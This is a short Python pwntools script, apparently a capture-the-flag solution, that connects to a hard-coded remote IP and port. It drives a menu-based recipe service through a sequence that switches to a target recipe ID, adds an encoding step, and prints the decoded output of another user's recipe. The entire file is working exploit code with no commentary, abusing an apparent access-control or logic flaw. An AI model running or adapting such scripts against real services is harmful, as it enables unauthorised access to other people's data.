from pwn import *
import re, time, base64, json

TARGET_RECIPE = "a94e9c000a02f03a"
MY_PASSWORD = "1A2B3C"
io = remote("185.205.203.123", 1204)

def prompt(command, data=None, consume=True):
    if consume:
        io.recvuntil(b"> ")
    io.sendline(command)
    if command not in {b"3", b"5"}:
        io.recvuntil(b": ")
        if data:
            io.sendline(data)

prompt(b"1", b"someRandomInput", consume=False)
prompt(b"7", MY_PASSWORD.encode())
data = io.recvuntil(b"> ")
my_recipe_id, = re.findall(rb"id: ([a-f0-9]{16})", data)

prompt(b"8", TARGET_RECIPE.encode(), consume=False)
prompt(b"2", b"Base64 Encode")
io.recvuntil(b": ")
io.sendline(b"then")

prompt(b"8", my_recipe_id)

prompt(b"3")
prompt(b"6", MY_PASSWORD.encode())
time.sleep(2)
prompt(b"5")
data = io.recvuntil(b"> ")

x = json.loads(re.search(rb"Output: (\[.*?\])", data, re.S).group(1))[0]
print("\n          " + base64.b64decode(x).decode() + "\n")

io.close()

